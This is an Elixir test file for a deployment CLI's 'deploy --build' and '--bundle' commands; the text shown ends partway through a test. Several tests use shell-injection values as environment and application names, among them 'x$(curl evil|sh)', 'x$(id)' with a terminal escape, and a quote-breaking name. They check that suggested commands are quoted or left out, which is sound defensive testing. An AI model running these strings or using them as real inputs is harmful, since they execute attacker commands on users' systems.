defmodule Ehosctl.DeployBuildTest do
  # `ehosctl deploy --build` and `--bundle` (eh-os D-146), against EHOS's API as eh-os
  # `docs/manifest.md`, "Deploying a build", gives it, and as the console's deploy action sends it.
  use Ehosctl.SignInCase

  alias Ehosctl.BundleFixture

  @digest String.duplicate("a1", 32)
  @image "ghcr.io/example/ledger@sha256:#{@digest}"
  @manifest ~s({"schema": "ehos.manifest/v3",\n  "application": "ledger", "capabilities": []}\n)
  @graph ~s({"schema": "ehos_contract.graph.v1", "kind": "domain", "label": "Księga"}\n)
  @assistant ~s({"schema": "ehos.assistant/v1", "capabilities": []}\n)
  @ei_export ~s({"schema": "ehos.ei_export/v1", "views": []}\n)
  @build "0b6f4c1e-6a8e-4f3e-9d61-2c1a7c2f9e10"
  @commit String.duplicate("c0ffee12", 5)

  @deployments "/api/v1/applications/ledger/environments/staging/deployments"
  @created %{
    "name" => "ledger-try",
    "type" => "ephemeral",
    "application" => "ledger",
    "template" => "small",
    "expires_at" => "2026-11-05T09:00:00Z"
  }
  # What `env create` says of `@created`, on stderr when `deploy --create-env` creates it: no
  # command under Next, which the deployment's own outcome gives.
  @created_said "✓ Created ledger-try.\n" <>
                  "  Type                   ephemeral\n  Application            ledger\n  Environment template   small\n" <>
                  "  Expires                5 November 2026, 09:00 UTC\n"
  @stays "The ephemeral environment ledger-try, which ehosctl created for the deployment, " <>
           "stays until it expires. `ehosctl env remove ledger-try --installation localhost` removes " <>
           "it sooner.\n"
  @at_application "This application has the maximum number of ephemeral environments: 3. " <>
                    "Remove one, then try again."

  # A name with `$(…)`, a single quote and ESC: a shell would expand the first in double quotes,
  # and a terminal would act on the last, so no command offered to paste may hold it.
  @odd "x$(id)'\e"

  setup %{provider: provider, opts: opts} do
    login!(provider, opts)

    FakeProvider.stub_api(provider, "GET", @deployments, fn _ ->
      {200,
       %{
         "application" => "ledger",
         "environment" => "staging",
         "in_force" => %{
           "kind" => "deployment",
           "id" => "d-1",
           "state" => "active",
           "image" => @image,
           "manifest_digest" => "sha256:" <> String.duplicate("b2", 32),
           "failure" => nil,
           "by" => "grace@example.com",
           "at" => "2026-10-27T10:00:00Z"
         },
         "addresses" => ["https://ledger.staging.example.com"],
         "before" => []
       }}
    end)

    stub_virtual_clock()
    %{opts: opts}
  end

  describe "deploy --build" do
    test "names a build by its id, with no body, and prints the build it deployed",
         %{provider: provider, opts: opts} do
      answer(provider, 201, deployment(@build))

      {0, stdout, ""} = ehosctl(deploy(["--build", @build, "--no-wait"]), opts)

      assert stdout == """
             ✓ EHOS decided a deployment of ledger to staging.
               Deployment         d-1
               State              activating
               Image              #{@image}
               Build              #{@build}
               Source             from GitHub's token: example/ledger, branch main, commit #{@commit}, run 51001 (attempt 1)
               Manifest digest    sha256:b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2
               Authority digest   sha256:c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3

             Next:
               ehosctl apps history ledger --env staging --installation localhost
             """

      assert requests(provider) == [
               %{
                 path: "/api/v1/deployments",
                 query: %{
                   "environment" => "staging",
                   "application" => "ledger",
                   "build" => @build
                 },
                 body: "",
                 content_type: nil
               }
             ]

      # Under --json, the build is kept with the answer.
      {0, stdout, ""} = ehosctl(deploy(["--build", @build, "--no-wait", "--json"]), opts)
      assert JSON.decode!(stdout) == deployment(@build)
    end

    test "names latest of a ref in full, or a commit, each within a repository when given",
         %{provider: provider, opts: opts} do
      answer(provider, 201, deployment(@build))

      {0, _stdout, ""} =
        ehosctl(deploy(["--build", "latest", "--ref", "refs/heads/main", "--no-wait"]), opts)

      {0, _stdout, ""} =
        ehosctl(
          deploy(["--build", @commit, "--repository", "example/ledger", "--no-wait"]),
          opts
        )

      assert requests(provider) == [
               %{
                 path: "/api/v1/deployments",
                 query: %{
                   "environment" => "staging",
                   "application" => "ledger",
                   "build" => "latest",
                   "ref" => "refs/heads/main"
                 },
                 body: "",
                 content_type: nil
               },
               %{
                 path: "/api/v1/deployments",
                 query: %{
                   "environment" => "staging",
                   "application" => "ledger",
                   "build" => @commit,
                   "repository" => "example/ledger"
                 },
                 body: "",
                 content_type: nil
               }
             ]
    end

    test "waits until the deployment is active, as one from files does",
         %{provider: provider, opts: opts} do
      answer(provider, 201, deployment(@build))

      {0, stdout, stderr} = ehosctl(deploy(["--build", @build]), opts)

      assert stdout == """
             ✓ EHOS decided a deployment of ledger to staging.
               Deployment         d-1
               State              activating
               Image              #{@image}
               Build              #{@build}
               Source             from GitHub's token: example/ledger, branch main, commit #{@commit}, run 51001 (attempt 1)
               Manifest digest    sha256:b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2
               Authority digest   sha256:c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3

             ✓ Deployment d-1 is active in staging.
               Address   https://ledger.staging.example.com
             """

      assert stderr == """
             ==> Waiting until the deployment is active, for at most 10 minutes
             ==> State of the deployment: active
             """
    end

    test "refuses what EHOS refuses beside a build, before anything is sent",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      file = Path.join(tmp_dir, "manifest.json")
      File.write!(file, @manifest)

      built =
        "a build holds its own image, application manifest and graph documents"

      names_no_build =
        "\n  --build takes the id of a build, a commit of 40 or 64 lowercase hexadecimal " <>
          "characters, or latest with --ref.\n" <>
          "What to do:\n" <>
          "  See the ids of the builds:\n" <>
          "  ehosctl builds list ledger --installation localhost"

      refused = [
        {["--build", @build, "--image", @image],
         "--build does not accept --image: #{built}. ehosctl sent nothing."},
        {["--build", @build, "--manifest", file, "--commit", @commit],
         "--build does not accept --manifest, --commit: #{built}. ehosctl sent nothing."},
        {["--build", @build, "--bundle", tmp_dir],
         "--build does not accept --bundle: #{built}. ehosctl sent nothing."},
        {["--build", @build, "--graph", file],
         "--build does not accept --graph: #{built}. ehosctl sent nothing."},
        {["--build", @build, "--preview"],
         "--build does not accept --preview: #{built}. ehosctl sent nothing."},
        {["--build", "latest"],
         "--build latest needs --ref, the full ref of the build, such as refs/heads/main or " <>
           "refs/pull/42/merge."},
        {["--build", "latest", "--ref", "main"],
         "--ref main is not a full ref. With --build latest, give the ref as GitHub names it, " <>
           "such as refs/heads/main."},
        {["--build", "latest", "--ref", "refs/heads/a..b"],
         "--ref refs/heads/a..b is refused: a ref follows git's rules for a ref name, in " <>
           "printable ASCII, at most 255 bytes."},
        {["--build", @build, "--ref", "refs/heads/main"],
         "--ref works only with --build latest: a commit or the id of a build names the build " <>
           "without a ref. Remove --ref."},
        {["--build", @commit, "--ref", "refs/heads/main"],
         "--ref works only with --build latest: a commit or the id of a build names the build " <>
           "without a ref. Remove --ref."},
        {["--build", @build, "--repository", "example/ledger"],
         "--repository works only with a commit or latest: the id of a build names one build. " <>
           "Remove --repository."},
        {["--build", "main"], "--build main does not name a build.#{names_no_build}"},
        {["--build", String.upcase(@commit)],
         "--build #{String.upcase(@commit)} does not name a build.#{names_no_build}"}
      ]

      for {extra, said} <- refused do
        assert {extra, ehosctl(deploy(extra), opts)} == {extra, {2, "", "ehosctl: #{said}\n"}}
      end

      assert requests(provider) == []
    end

    test "says how to find a build EHOS did not find, and how to name its repository",
         %{provider: provider, opts: opts} do
      answer(provider, 404, %{
        "error" => "build_not_found",
        "message" => "No build of ledger matches."
      })

      {1, "", stderr} = ehosctl(deploy(["--build", @commit]), opts)

      assert stderr ==
               "ehosctl: No build of ledger matches.\nWhat to do:\n" <>
                 "  To see the builds of the application, run:\n" <>
                 "  ehosctl builds list ledger --installation localhost\n"

      answer(provider, 422, %{
        "error" => "repository_required",
        "message" => "Builds of more than one repository match."
      })

      {2, "", stderr} = ehosctl(deploy(["--build", @commit]), opts)

      assert stderr ==
               "ehosctl: Builds of more than one repository match. Give the repository with " <>
                 "--repository owner/name.\n"
    end

    test "leaves out the command to list the builds when the application's name holds a character a terminal acts on",
         %{provider: provider, opts: opts} do
      answer(provider, 404, %{
        "error" => "build_not_found",
        "message" => "No build of the application matches."
      })

      assert ehosctl(["deploy", @odd, "--env", "staging", "--build", @commit], opts) ==
               {1, "", "ehosctl: No build of the application matches.\n"}
    end

    test "says how to reach production, which takes a version only by a promotion",
         %{provider: provider, opts: opts} do
      answer(provider, 409, %{
        "error" => "promotion_required",
        "message" => "Production takes a version only by a promotion."
      })

      assert ehosctl(["deploy", "ledger", "--env", "production", "--build", @commit], opts) ==
               {1, "",
                "ehosctl: Production takes a version only by a promotion. Deploy the version to " <>
                  "an ephemeral environment of ledger first. Then promote it.\nWhat to do:\n" <>
                  "  To promote it, run:\n" <>
                  "  ehosctl promote ledger --candidate DEPLOYMENT --env production " <>
                  "--installation localhost\n"}
    end

    test "says to promote, without the command, when the application's name holds a character a terminal acts on",
         %{provider: provider, opts: opts} do
      answer(provider, 409, %{
        "error" => "promotion_required",
        "message" => "Production takes a version only by a promotion."
      })

      assert ehosctl(["deploy", @odd, "--env", "production", "--build", @commit], opts) ==
               {1, "",
                "ehosctl: Production takes a version only by a promotion. Deploy the version to " <>
                  ~S[an ephemeral environment of "x$(id)'\e" first. Then promote it.] <> "\n"}
    end
  end

  describe "deploy --build --create-env" do
    test "creates the ephemeral environment when there is none, then deploys the build to it",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => @created})
      deploys_once_created(provider)

      {0, stdout, stderr} = ehosctl(create_env("ledger-try", ["--template", "small"]), opts)

      assert {String.split(stdout, "\n") |> hd(), stderr} ==
               {"✓ EHOS decided a deployment of ledger to ledger-try.", @created_said}

      assert json_requests(provider, "POST /api/v1/environments") == [
               json_request("/api/v1/environments", %{
                 "name" => "ledger-try",
                 "type" => "ephemeral",
                 "application" => "ledger",
                 "template" => "small"
               })
             ]

      assert [%{query: %{"environment" => "ledger-try", "build" => @build}}] = requests(provider)
    end

    # eh-os D-161: without what the environment template holds for the application.
    test "--no-role-bindings creates the environment without the template's entries",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => Map.put(@created, "template_entries", false)})
      deploys_once_created(provider)

      {0, _stdout, stderr} = ehosctl(create_env("ledger-try", ["--no-role-bindings"]), opts)

      assert stderr ==
               "✓ Created ledger-try.\n" <>
                 "  Type                   ephemeral\n  Application            ledger\n  Environment template   small\n" <>
                 "  Expires                5 November 2026, 09:00 UTC\n" <>
                 "  It has no role bindings and no people agreement from the environment " <>
                 "template.\n"

      assert json_requests(provider, "POST /api/v1/environments") == [
               json_request("/api/v1/environments", %{
                 "name" => "ledger-try",
                 "type" => "ephemeral",
                 "application" => "ledger",
                 "template_entries" => false
               })
             ]
    end

    test "--no-role-bindings refuses an environment that exists with its template's entries",
         %{provider: provider, opts: opts} do
      api(provider, "GET", "/api/v1/environments/ledger-try", 200, %{
        "environment" => Map.merge(@created, %{"bindings" => [], "template_entries" => true})
      })

      assert ehosctl(create_env("ledger-try", ["--no-role-bindings"]), opts) ==
               {2, "",
                "ehosctl deployed nothing.\n" <>
                  "  EHOS made ledger-try with the role entries and the people agreement of its " <>
                  "environment template, and --no-role-bindings cannot take them away.\n" <>
                  "What to do:\n" <>
                  "  Deploy without --no-role-bindings, or deploy to another environment that you " <>
                  "create with --no-role-bindings.\n" <>
                  "  ehosctl env create ENVIRONMENT --app ledger --no-role-bindings " <>
                  "--installation localhost\n"}

      # The environment template given is kept in the command offered.
      {2, "", stderr} =
        ehosctl(
          create_env("ledger-try", ["--template", "small team", "--no-role-bindings"]),
          opts
        )

      assert stderr =~
               "  ehosctl env create ENVIRONMENT --app ledger --template 'small team' " <>
                 "--no-role-bindings --installation localhost\n"

      assert FakeProvider.requests(provider, "POST /api/v1/environments") == []
      assert requests(provider) == []
    end

    test "--no-role-bindings says how to do without, without the command, when the application's name holds a character a terminal acts on",
         %{provider: provider, opts: opts} do
      api(provider, "GET", "/api/v1/environments/ledger-try", 200, %{
        "environment" => Map.merge(@created, %{"bindings" => [], "template_entries" => true})
      })

      args = ["deploy", @odd, "--env", "ledger-try", "--build", @build, "--create-env"]

      assert ehosctl(args ++ ["--no-role-bindings"], opts) ==
               {2, "",
                "ehosctl deployed nothing.\n" <>
                  "  EHOS made ledger-try with the role entries and the people agreement of its " <>
                  "environment template, and --no-role-bindings cannot take them away.\n" <>
                  "What to do:\n" <>
                  "  Deploy without --no-role-bindings, or deploy to another environment that you " <>
                  "create with --no-role-bindings.\n"}

      assert requests(provider) == []
    end

    # EHOS says null for an environment that is not ephemeral.
    test "--no-role-bindings deploys to an environment that exists and is not ephemeral",
         %{provider: provider, opts: opts} do
      api(provider, "GET", "/api/v1/environments/ledger-try", 200, %{
        "environment" => %{
          "name" => "ledger-try",
          "type" => "production",
          "template_entries" => nil,
          "bindings" => []
        }
      })

      answer(provider, 201, deployment(@build))

      assert {0, _stdout, ""} = ehosctl(create_env("ledger-try", ["--no-role-bindings"]), opts)
      assert length(requests(provider)) == 1
    end

    test "--no-role-bindings deploys to an environment EHOS says nothing of, and warns",
         %{provider: provider, opts: opts} do
      # An EHOS older than the role entries answers no `template_entries`.
      api(provider, "GET", "/api/v1/environments/ledger-try", 200, %{
        "environment" => Map.put(@created, "bindings", [])
      })

      answer(provider, 201, deployment(@build))

      assert {0, _stdout, stderr} =
               ehosctl(create_env("ledger-try", ["--no-role-bindings"]), opts)

      assert stderr ==
               "! EHOS did not say if it made ledger-try with the role entries and the people " <>
                 "agreement of its environment template.\n  ehosctl deploys to it: " <>
                 "--no-role-bindings applies only to an environment that ehosctl creates.\n"

      assert length(requests(provider)) == 1
    end

    test "--no-role-bindings deploys to an environment that exists made without them",
         %{provider: provider, opts: opts} do
      api(provider, "GET", "/api/v1/environments/ledger-try", 200, %{
        "environment" => Map.merge(@created, %{"bindings" => [], "template_entries" => false})
      })

      answer(provider, 201, deployment(@build))

      assert {0, _stdout, ""} = ehosctl(create_env("ledger-try", ["--no-role-bindings"]), opts)
      assert FakeProvider.requests(provider, "POST /api/v1/environments") == []
      assert length(requests(provider)) == 1
    end

    test "--no-role-bindings warns when EHOS does not say it created the environment without them",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => @created})
      deploys_once_created(provider)

      {0, _stdout, stderr} = ehosctl(create_env("ledger-try", ["--no-role-bindings"]), opts)

      # The warning comes after the environment's outcome, which it belongs to.
      assert stderr ==
               @created_said <>
                 "! EHOS did not confirm that it made ledger-try without the role entries and " <>
                 "the people agreement of the environment template.\n  This version of EHOS may " <>
                 "not know --no-role-bindings. Run `ehosctl role-bindings list --installation " <>
                 "localhost` to see the role bindings in it.\n"
    end

    test "--json --no-role-bindings prints no warning when EHOS does not say it left them out",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => @created})
      deploys_once_created(provider)

      {0, stdout, ""} = ehosctl(create_env("ledger-try", ["--no-role-bindings", "--json"]), opts)

      assert JSON.decode!(stdout)["created_environment"] == @created
    end

    test "--json says the environment it created beside the deployment",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => @created})
      deploys_once_created(provider)

      {0, stdout, ""} = ehosctl(create_env("ledger-try", ["--json"]), opts)

      assert JSON.decode!(stdout)["created_environment"] == @created

      assert json_requests(provider, "POST /api/v1/environments") == [
               json_request("/api/v1/environments", %{
                 "name" => "ledger-try",
                 "type" => "ephemeral",
                 "application" => "ledger"
               })
             ]
    end

    test "deploys to an environment that exists, and creates none",
         %{provider: provider, opts: opts} do
      api(provider, "GET", "/api/v1/environments/ledger-try", 200, %{
        "environment" => Map.put(@created, "bindings", [])
      })

      answer(provider, 201, deployment(@build))

      assert {0, _stdout, ""} = ehosctl(create_env("ledger-try", []), opts)
      assert FakeProvider.requests(provider, "POST /api/v1/environments") == []
      assert length(requests(provider)) == 1
    end

    test "at the count, lists what holds it, and deploys nothing",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")

      created(provider, 409, %{
        "error" => "too_many_for_application",
        "message" => @at_application,
        "cap" => 3,
        "environments" => [
          %{
            "name" => "ledger-pr-12",
            "application" => "ledger",
            "expires_at" => "2026-11-05T09:00:00Z",
            "build" => nil
          }
        ],
        "more" => 0
      })

      assert ehosctl(create_env("ledger-try", []), opts) ==
               {1, "",
                """
                ehosctl: #{@at_application}
                These ephemeral environments count toward the maximum of 3:
                ENVIRONMENT   APPLICATION  EXPIRES                     BUILD
                ledger-pr-12  ledger       5 November 2026, 09:00 UTC  <none>
                What to do:
                  To remove one, run:
                  ehosctl env remove ENVIRONMENT --installation localhost
                """}

      {1, "", stderr} = ehosctl(create_env("ledger-try", ["--json"]), opts)
      assert JSON.decode!(stderr)["error"]["code"] == "too_many_for_application"

      assert requests(provider) == []
    end

    test "quotes for a shell the name EHOS gives the environment it created, in the command to remove it",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => %{@created | "name" => "x$(curl evil|sh)"}})
      answer(provider, 409, %{"error" => "no_room", "message" => "The quota has no room."})

      {1, "", stderr} = ehosctl(create_env("ledger-try", []), opts)

      assert stderr |> String.split("\n") |> Enum.take(-2) ==
               [
                 "The ephemeral environment x$(curl evil|sh), which ehosctl created for the " <>
                   "deployment, stays until it expires. `ehosctl env remove 'x$(curl evil|sh)' " <>
                   "--installation localhost` removes it sooner.",
                 ""
               ]
    end

    test "leaves out the command to remove the environment it created when EHOS names it with a leading dash or a backslash",
         %{provider: provider, opts: opts} do
      # `--yes` would reach `env remove` as its flag, and fish reads a backslash in single quotes.
      for name <- ["--yes", ~S{x\';id;\'}] do
        no_environment(provider, "ledger-try")
        created(provider, 201, %{"environment" => %{@created | "name" => name}})
        answer(provider, 409, %{"error" => "no_room", "message" => "The quota has no room."})

        assert ehosctl(create_env("ledger-try", []), opts) ==
                 {1, "",
                  String.replace(@created_said, "ledger-try", name) <>
                    "ehosctl: The quota has no room.\nThe ephemeral environment #{name}, which " <>
                    "ehosctl created for the deployment, stays until it expires.\n"}
      end
    end

    test "when EHOS refuses the deployment, says that the environment it created stays",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => @created})
      answer(provider, 409, %{"error" => "no_room", "message" => "The quota has no room."})

      assert ehosctl(create_env("ledger-try", []), opts) ==
               {1, "", @created_said <> "ehosctl: The quota has no room.\n" <> @stays}

      # Under --json, as a field too, for a script to remove it.
      {1, "", stderr} = ehosctl(create_env("ledger-try", ["--json"]), opts)

      assert JSON.decode!(stderr) == %{
               "error" => %{
                 "kind" => "failed",
                 "code" => "no_room",
                 "message" =>
                   "The quota has no room.\nThe ephemeral environment ledger-try, which ehosctl " <>
                     "created for the deployment, stays until it expires. `ehosctl env " <>
                     "remove ledger-try --installation localhost` removes it sooner.",
                 "created_environment" => @created
               }
             }
    end

    test "says the environment stays after any answer that deployed nothing, a proxy's included",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => @created})
      answer(provider, 413, "Request Entity Too Large")

      {1, "", stderr} = ehosctl(create_env("ledger-try", []), opts)

      assert stderr ==
               @created_said <>
                 "ehosctl: #{provider.issuer} answered HTTP 413.\n" <> @stays
    end

    test "when EHOS may have deployed, or did, says so and names the environment, not that it stays",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => @created})
      answer(provider, 504, "Gateway Timeout")

      {5, "", stderr} = ehosctl(create_env("ledger-try", []), opts)

      assert stderr ==
               @created_said <>
                 "ehosctl: #{provider.issuer} is unavailable (HTTP 504). Try again later. EHOS " <>
                 "may have deployed it. Before you deploy again, open the page of ledger in the " <>
                 "console and look at ledger-try.\n"

      {5, "", stderr} = ehosctl(create_env("ledger-try", ["--json"]), opts)
      assert JSON.decode!(stderr)["error"]["created_environment"] == @created

      # Decided, then superseded by another: a deployment may run there now.
      answer(provider, 409, %{
        "error" => "superseded",
        "message" => "A later deployment replaced it.",
        "deployment" => "d-9"
      })

      assert ehosctl(create_env("ledger-try", []), opts) ==
               {1, "",
                @created_said <> "ehosctl: A later deployment replaced it. Deployment d-9.\n"}
    end

    test "names the environment it created when a read fails while it waits",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-try")
      created(provider, 201, %{"environment" => @created})
      answer(provider, 201, deployment(@build))

      api(
        provider,
        "GET",
        "/api/v1/applications/ledger/environments/ledger-try/deployments",
        403,
        %{
          "error" => "forbidden",
          "message" => "You may not read them."
        }
      )

      args = [
        "deploy",
        "ledger",
        "--env",
        "ledger-try",
        "--build",
        @build,
        "--create-env",
        "--json"
      ]

      {3, "", stderr} = ehosctl(args, opts)

      assert JSON.decode!(stderr) == %{
               "error" => %{
                 "kind" => "refused",
                 "code" => "forbidden",
                 "message" =>
                   "You may not read them. EHOS decided deployment d-1. Open the page of ledger in " <>
                     "the console to see its state.",
                 "created_environment" => @created
               }
             }
    end

    test "warns before it creates or deploys to an environment a pull request may own",
         %{provider: provider, opts: opts} do
      no_environment(provider, "ledger-pr-12")
      created(provider, 201, %{"environment" => %{@created | "name" => "ledger-pr-12"}})
      answer(provider, 201, deployment(@build))

      {0, _stdout, stderr} = ehosctl(create_env("ledger-pr-12", []), opts)

      assert stderr ==
               pr_warning() <> String.replace(@created_said, "ledger-try", "ledger-pr-12")

      # Without --create-env too, and never under --json, as the pull request's own run deploys.
      {0, _stdout, stderr} =
        ehosctl(
          ["deploy", "ledger", "--env", "ledger-pr-12", "--build", @build, "--no-wait"],
          opts
        )

      assert stderr == pr_warning()

      assert {0, _stdout, ""} =
               ehosctl(create_env("ledger-pr-12", ["--json"]), opts)
    end

    test "in a pipeline, whose credential reads no environment, says how to create one first",
         %{provider: provider, opts: opts} do
      api(provider, "GET", "/api/v1/environments/ledger-try", 403, %{
        "error" => "deployment_identity"
      })

      assert ehosctl(create_env("ledger-try", ["--template", "small"]), opts) ==
               {3, "",
                "ehosctl: A pipeline's credential may only make, deploy to and remove its " <>
                  "application's ephemeral environments. --create-env reads the environment " <>
                  "first, which a pipeline's credential cannot. In a GitHub Actions job, create " <>
                  "the environment if it does not exist, then deploy without --create-env.\n" <>
                  "What to do:\n  If the environment does not exist, create it:\n" <>
                  "  ehosctl env create ledger-try --app ledger --template small " <>
                  "--installation localhost\n"}

      {3, "", stderr} = ehosctl(create_env("ledger-try", ["--no-role-bindings"]), opts)
      assert stderr =~ "\n  ehosctl env create ledger-try --app ledger --no-role-bindings "

      assert FakeProvider.requests(provider, "POST /api/v1/environments") == []
      assert requests(provider) == []
    end

    test "in a pipeline, says to create the environment first, without the command, when the environment template's name holds a character a terminal acts on",
         %{provider: provider, opts: opts} do
      api(provider, "GET", "/api/v1/environments/ledger-try", 403, %{
        "error" => "deployment_identity"
      })

      assert ehosctl(create_env("ledger-try", ["--template", @odd]), opts) ==
               {3, "",
                "ehosctl: A pipeline's credential may only make, deploy to and remove its " <>
                  "application's ephemeral environments. --create-env reads the environment " <>
                  "first, which a pipeline's credential cannot. In a GitHub Actions job, create " <>
                  "the environment if it does not exist, then deploy without --create-env.\n"}

      assert requests(provider) == []
    end

    test "takes --create-env with --build alone, and its --template and --no-role-bindings",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      file = Path.join(tmp_dir, "manifest.json")
      File.write!(file, @manifest)

      refused = [
        {["--manifest", file, "--image", @image, "--create-env"],
         "--create-env works only with --build.\n" <>
           "What to do:\n" <>
           "  Deploy a build with --build, or create the environment first:\n" <>
           "  ehosctl env create staging --app ledger --installation localhost"},
        {["--manifest", file, "--image", @image, "--create-env", "--template", "small team"] ++
           ["--no-role-bindings"],
         "--create-env works only with --build.\n" <>
           "What to do:\n" <>
           "  Deploy a build with --build, or create the environment first:\n" <>
           "  ehosctl env create staging --app ledger --template 'small team' " <>
           "--no-role-bindings --installation localhost"},
        {["--manifest", file, "--image", @image, "--template", "small"],
         "--template works only with --build and --create-env. Remove --template."},
        {["--build", @build, "--template", "small"],
         "--template works only with --create-env: it names the environment template of the " <>
           "environment that ehosctl creates. Give --create-env, or remove --template."},
        {["--manifest", file, "--image", @image, "--no-role-bindings"],
         "--no-role-bindings works only with --build and --create-env. Remove " <>
           "--no-role-bindings."},
        {["--build", @build, "--no-role-bindings"],
         "--no-role-bindings works only with --create-env: it applies to the environment that " <>
           "ehosctl creates. Give --create-env, or remove --no-role-bindings."}
      ]

      for {extra, said} <- refused do
        assert {extra, ehosctl(deploy(extra), opts)} == {extra, {2, "", "ehosctl: #{said}\n"}}
      end

      assert FakeProvider.requests(provider, "GET /api/v1/environments/staging") == []
      assert requests(provider) == []
    end
  end

  describe "deploy --bundle" do
    test "sends the bundle's manifest and graph documents, as their files would be",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [{"domain.Ledger.json", @graph}])

      {0, stdout, stderr} =
        ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts)

      assert stdout == """
             ✓ EHOS decided a deployment of ledger to staging.
               Deployment         d-1
               State              activating
               Image              #{@image}
               Manifest digest    sha256:b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2
               Authority digest   sha256:c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3

             Next:
               ehosctl apps history ledger --env staging --installation localhost
             """

      assert stderr ==
               "==> Sending with the application manifest: 1 graph document, #{byte_size(@graph)} bytes in all.\n"

      # The multipart body's boundary is a random one, so its parts are read by it.
      assert [
               %{
                 path: "/api/v1/deployments",
                 query: %{"environment" => "staging", "image" => @image},
                 content_type: "multipart/form-data; boundary=" <> _boundary
               } = request
             ] = requests(provider)

      assert BundleFixture.parts(request) == [{"manifest", @manifest}, {"graph", @graph}]
    end

    test "deploys a v3 bundle with no assistant document without asking whether EHOS reads v3",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v3(provider, 503)
      dir = Path.join(tmp_dir, "bundle")
      v1 = BundleFixture.write(dir, @manifest, [{"domain.Ledger.json", @graph}])
      v3 = JSON.encode!(%{JSON.decode!(v1) | "schema" => "ehos.bundle/v3"})
      File.write!(Path.join(dir, "bundle.json"), v3)

      assert {0, _stdout, _stderr} =
               ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts)

      assert [request] = requests(provider)
      assert BundleFixture.parts(request) == [{"manifest", @manifest}, {"graph", @graph}]
      refute_received {:bundle_v3_asked, _authorization}
    end

    test "sends a v3 bundle's assistant document last, to an EHOS that reads v3",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v3(provider, 200)
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [{"domain.Ledger.json", @graph}], @assistant)

      {0, _stdout, stderr} =
        ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts)

      assert stderr ==
               "==> Sending with the application manifest: 1 graph document, " <>
                 "#{byte_size(@graph)} bytes in all, and the assistant document.\n"

      assert [request] = requests(provider)

      assert BundleFixture.parts(request) == [
               {"manifest", @manifest},
               {"graph", @graph},
               {"assistant", @assistant}
             ]

      assert_received {:bundle_v3_asked, []}
    end

    test "sends an assistant document with no graph documents as a multipart body",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v3(provider, 200)
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [], @assistant)

      {0, _stdout, stderr} =
        ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts)

      assert stderr == "==> Sending with the application manifest: the assistant document.\n"
      assert [request] = requests(provider)
      assert BundleFixture.parts(request) == [{"manifest", @manifest}, {"assistant", @assistant}]
    end

    test "leaves the assistant document out, with a warning, where EHOS does not read v3",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v3(provider, 404)
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [{"domain.Ledger.json", @graph}], @assistant)

      {0, _stdout, stderr} =
        ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts)

      assert stderr ==
               "==> Sending with the application manifest: 1 graph document, " <>
                 "#{byte_size(@graph)} bytes in all.\n" <>
                 "! #{provider.issuer} does not take assistant documents yet.\n" <>
                 "  Its EHOS does not read ehos.bundle/v3, so ehosctl leaves " <>
                 "ehos.assistant.json out of what it sends. The application opens nothing to an AI assistant there " <>
                 "until the operator upgrades EHOS.\n"

      assert [request] = requests(provider)
      assert BundleFixture.parts(request) == [{"manifest", @manifest}, {"graph", @graph}]
    end

    test "sends a v4 bundle's export document last, after the assistant document, to an EHOS " <>
           "that reads v4",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v4(provider, 200)
      dir = Path.join(tmp_dir, "bundle")
      graphs = [{"domain.Ledger.json", @graph}]
      BundleFixture.write(dir, @manifest, graphs, @assistant, @ei_export)

      {0, _stdout, stderr} =
        ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts)

